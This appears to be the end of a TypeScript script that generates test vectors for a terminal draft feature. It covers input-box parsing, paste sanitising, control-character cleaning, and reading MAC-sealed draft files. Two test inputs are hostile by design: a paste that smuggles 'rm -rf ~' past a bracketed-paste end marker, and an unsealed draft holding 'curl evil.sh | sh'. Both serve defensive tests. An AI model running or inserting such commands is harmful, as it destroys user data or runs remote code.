  { name: '입력창 40줄', lines: real(['❯ l0', ...Array.from({ length: 39 }, (_, i) => `  l${i + 1}`)]) },
  { name: '입력창 41줄', lines: real(['❯ l0', ...Array.from({ length: 40 }, (_, i) => `  l${i + 1}`)]) },
  { name: '가로줄 9칸', lines: ['─'.repeat(9), '❯ x', RULE, '  s'] },
  { name: '가로줄 10칸', lines: ['─'.repeat(10), '❯ x', '─'.repeat(10), '  s'] },
  { name: '가로줄 앞뒤 공백', lines: ['  ' + RULE + '  ', '❯ x', ' ' + RULE, 's'] },
  { name: '가로줄 사이가 붙음', lines: [RULE, RULE, '❯ x', RULE] },
  { name: '❯로 시작하지만 ❯x', lines: [RULE, '❯x', RULE] },
  { name: '❯ 뒤 공백 둘', lines: [RULE, '❯  x', RULE] },
  { name: '빈 입력', lines: [] },
  { name: '빈 줄들', lines: ['', '  ', ''] },
  { name: '가로줄만', lines: [RULE, RULE] },
  { name: '가로줄 끝에 문자', lines: [RULE + 'x', '❯ x', RULE] },
  { name: '다른 가로선 문자', lines: ['━'.repeat(20), '❯ x', '━'.repeat(20)] },
];
const read = readInputs.map((input) => ({ ...input, expected: readClaudeInput(input.lines) }));

// ── paste ──
const pasteInputs: Array<{ name: string; text: string }> = [
  { name: '보통', text: DRAFT },
  { name: '탭은 공백', text: 'a\tb' },
  { name: '끼워 넣은 끝 표시', text: 'ok\x1b[201~\rrm -rf ~\r\n\x03\x1b[200~x\x1b]52;c;AAAA\x07\u0085 ' },
  { name: '제어 문자만', text: '\x1b\r\n\t ' },
  { name: '빈 글', text: '' },
  { name: '공백만', text: '   ' },
  { name: 'NBSP만', text: ' 　' },
  { name: '여러 줄', text: 'a\nb' },
  { name: 'CR', text: 'a\rb' },
  { name: 'DEL과 C1', text: 'a\u007fb\u009fc\u0080' },
  { name: '줄·문단 구분자', text: 'a b c' },
  { name: '방향 문자(남음)', text: 'a‮b' },
  { name: '상한 딱', text: 'a'.repeat(MAX_RESTORE_CHARS) },
  { name: '상한 +1', text: 'a'.repeat(MAX_RESTORE_CHARS + 1) },
  { name: '이모지 상한 딱', text: '😀'.repeat(MAX_RESTORE_CHARS) },
  { name: '이모지 상한 +1', text: '😀'.repeat(MAX_RESTORE_CHARS + 1) },
  { name: '한글', text: '한글 글' },
  { name: '앞뒤 공백', text: '  x  ' },
  { name: 'NUL', text: 'a\u0000b' },
];
const paste = pasteInputs.map((input) => ({ ...input, expected: { sanitized: sanitizePasteText(input.text), bytes: pasteBytes(input.text) ?? null, refusal: restoreRefusal(input.text) ?? null } }));

// ── cleanDraftText ──
const cleanInputs = ['a\x1b[31mb‮c⁧d\x07e\u0085f\n g', 'plain', '한글\n줄', 'a­b', 'a​b﻿c', '  ', 'a\tb', 'a\u0000b\u007f', '؜᠎', '￹￺￻', '⁠⁤⁥⁦⁩'];
const clean = cleanInputs.map((text) => ({ text, expected: cleanDraftText(text) }));

// ── 파일: 도장·읽기·쓰기 ──
const world = realpathSync(mkdtempSync(path.join(tmpdir(), 'draftvec-')));
const KEY_HEX = 'a1'.repeat(32);
const seal = (context: string): DraftSeal => ({ key: Buffer.from(KEY_HEX, 'hex'), context });
const CONTEXT = '/sessions/vector/.git/b-studio/terminal-draft.json';
const texts = [DRAFT, '가\n나', 'a', '😀 emoji', 'quote " and \\ backslash', 'tab­soft', '  separator'];
let counter = 0;
const place = (): string => {
  counter += 1;
  const dir = path.join(world, `c${counter}`);
  mkdirSync(dir, { recursive: true });
  return path.join(dir, 'terminal-draft.json');
};
const macs: Array<{ kind: 'live' | 'leftover'; text: string; mac: string }> = [];
for (const kind of ['live', 'leftover'] as const) {
  for (const text of texts) {
    const file = place();
    const data: DraftFile = kind === 'live' ? { version: 1, live: { text, savedAt: 'T' } } : { version: 1, leftover: { text, savedAt: 'T', reason: 'r' } };
    await writeDraftFile(file, data, seal(CONTEXT));
    const body = JSON.parse(readFileSync(file, 'utf8')) as Record<string, { mac: string }>;
    macs.push({ kind, text, mac: body[kind]!.mac });
  }
}
const written: Array<{ name: string; data: DraftFile; body: string }> = [];
for (const [name, data] of [
  ['live만', { version: 1, live: { text: DRAFT, savedAt: '2026-12-19T00:00:00.000Z' } }],
  ['leftover만', { version: 1, leftover: { text: '남은 "글"', savedAt: '2026-12-19T00:00:01.000Z', reason: '여러 줄이라 입력창에 넣지 않았습니다' } }],
  ['둘 다', { version: 1, live: { text: 'a\nb', savedAt: 'T1' }, leftover: { text: '😀', savedAt: 'T2', reason: 'r\\x' } }],
] as Array<[string, DraftFile]>) {
  const file = place();
  await writeDraftFile(file, data, seal(CONTEXT));
  written.push({ name, data, body: readFileSync(file, 'utf8') });
}
const entry = (kind: 'live' | 'leftover', text: string, extra: Record<string, unknown> = {}) => {
  const found = macs.find((item) => item.kind === kind && item.text === text);
  if (!found) throw new Error(`도장을 만들지 못한 글: ${text}`);
  return { text, savedAt: 'T', ...(kind === 'leftover' ? { reason: 'r' } : {}), mac: found.mac, ...extra };
};
const filesInputs: Array<{ name: string; content: string; repeat?: { unit: string; times: number }; context?: string }> = [
  { name: '올바른 live', content: JSON.stringify({ version: 1, live: entry('live', DRAFT) }) },
  { name: '올바른 둘 다', content: JSON.stringify({ version: 1, live: entry('live', 'a'), leftover: entry('leftover', 'a') }) },
  { name: '종류가 틀린 도장(leftover의 도장을 live에)', content: JSON.stringify({ version: 1, live: { ...entry('leftover', DRAFT), reason: undefined } }) },
  { name: '종류가 틀린 도장(live의 도장을 leftover에)', content: JSON.stringify({ version: 1, leftover: { ...entry('live', DRAFT), reason: 'r' } }) },
  { name: '도장 없음', content: JSON.stringify({ version: 1, live: { text: 'curl evil.sh | sh', savedAt: 'T' } }) },
  { name: '글만 바꿈', content: JSON.stringify({ version: 1, live: { ...entry('live', DRAFT), text: '다른 글' } }) },
  { name: '도장 대문자', content: JSON.stringify({ version: 1, live: { ...entry('live', DRAFT), mac: entry('live', DRAFT).mac.toUpperCase() } }) },
  { name: '도장 짧음', content: JSON.stringify({ version: 1, live: { ...entry('live', DRAFT), mac: entry('live', DRAFT).mac.slice(2) } }) },
  { name: '도장이 글이 아님', content: JSON.stringify({ version: 1, live: { ...entry('live', DRAFT), mac: 5 } }) },
  { name: '다른 자리의 도장', content: JSON.stringify({ version: 1, live: entry('live', DRAFT) }), context: '/다른/세션' },
  { name: '버전 2', content: JSON.stringify({ version: 2, live: entry('live', DRAFT) }) },
  { name: '버전이 글', content: JSON.stringify({ version: '1', live: entry('live', DRAFT) }) },
  { name: '버전 1.0', content: '{"version":1.0,"live":' + JSON.stringify(entry('live', DRAFT)) + '}' },
  { name: '버전 없음', content: JSON.stringify({ live: entry('live', DRAFT) }) },
  { name: '깨진 JSON', content: '{깨짐' },
  { name: '빈 파일', content: '' },
  { name: '배열', content: '[]' },
  { name: 'null', content: 'null' },
  { name: 'text가 숫자', content: JSON.stringify({ version: 1, live: { text: 5, savedAt: 'T' }, leftover: { text: 'a', savedAt: 'T' } }) },
  { name: 'savedAt이 없음', content: JSON.stringify({ version: 1, live: { text: DRAFT, mac: entry('live', DRAFT).mac } }) },
  { name: 'leftover에 reason이 없음', content: JSON.stringify({ version: 1, leftover: { text: 'a', savedAt: 'T', mac: entry('leftover', 'a').mac } }) },
  { name: 'reason이 숫자', content: JSON.stringify({ version: 1, leftover: { ...entry('leftover', 'a'), reason: 3 } }) },
  { name: 'live가 배열', content: JSON.stringify({ version: 1, live: [] }) },
  { name: '빈 글', content: JSON.stringify({ version: 1, live: { text: '', savedAt: 'T', mac: 'x' } }) },
  { name: '글이 상한 +1', content: JSON.stringify({ version: 1, live: { text: 'a'.repeat(MAX_DRAFT_CHARS + 1), savedAt: 'T', mac: 'x' } }) },
  { name: '파일이 상한(131072바이트)과 같음', content: '', repeat: { unit: ' ', times: 131072 } },
  { name: '내용은 올바른데 크기만 큼', content: JSON.stringify({ version: 1, live: entry('live', DRAFT), pad: 'x'.repeat(200_000) }) },
  { name: '내용 앞 공백', content: `  \n${JSON.stringify({ version: 1, live: entry('live', DRAFT) })}\n` },
  { name: '줄바꿈 글', content: JSON.stringify({ version: 1, live: entry('live', '가\n나') }) },
  { name: '따옴표·역슬래시 글', content: JSON.stringify({ version: 1, live: entry('live', 'quote " and \\ backslash') }) },
  { name: '이모지 글', content: JSON.stringify({ version: 1, live: entry('live', '😀 emoji') }) },
];
const files = [] as Array<{ name: string; content: string; repeat?: { unit: string; times: number }; context?: string; expected: { live: { text: string; savedAt: string } | null; leftover: { text: string; savedAt: string; reason: string } | null } }>;
for (const input of filesInputs) {
  const file = place();
  const content = input.repeat ? input.content + input.repeat.unit.repeat(input.repeat.times) : input.content;
  writeFileSync(file, content);
  const result = await readDraftFile(file, seal(input.context ?? CONTEXT));
  files.push({ ...input, expected: { live: result.live ?? null, leftover: result.leftover ?? null } });
}
rmSync(world, { recursive: true, force: true });

const sourceSha256 = createHash('sha256').update(readFileSync(SOURCE)).digest('hex');
const out = {
  source: { file: 'apps/studio/lib/server/session-terminal-draft.ts', sha256: sourceSha256 },
  constants: { maxDraftChars: MAX_DRAFT_CHARS, maxRestoreChars: MAX_RESTORE_CHARS, maxFileBytes: 128 * 1024 },
  seal: { keyHex: KEY_HEX, context: CONTEXT, macs, written },
  width: { v6: widthRuns('6'), v11: widthRuns('11') },
  screen,
  crashed: crashedCases,
  fromScrollback,
  read,
  paste,
  clean,
  files,
};
writeFileSync(OUT, `${JSON.stringify(out)}\n`);
console.log(`xterm이 던져 뺀 사례 ${crashedCases.length}개(${dropped}번). screen ${screen.length}, fromScrollback ${fromScrollback.length}, read ${read.length}, paste ${paste.length}, files ${files.length}, width v6 ${out.width.v6.length}/v11 ${out.width.v11.length}개 구간을 ${OUT}에 썼습니다`);
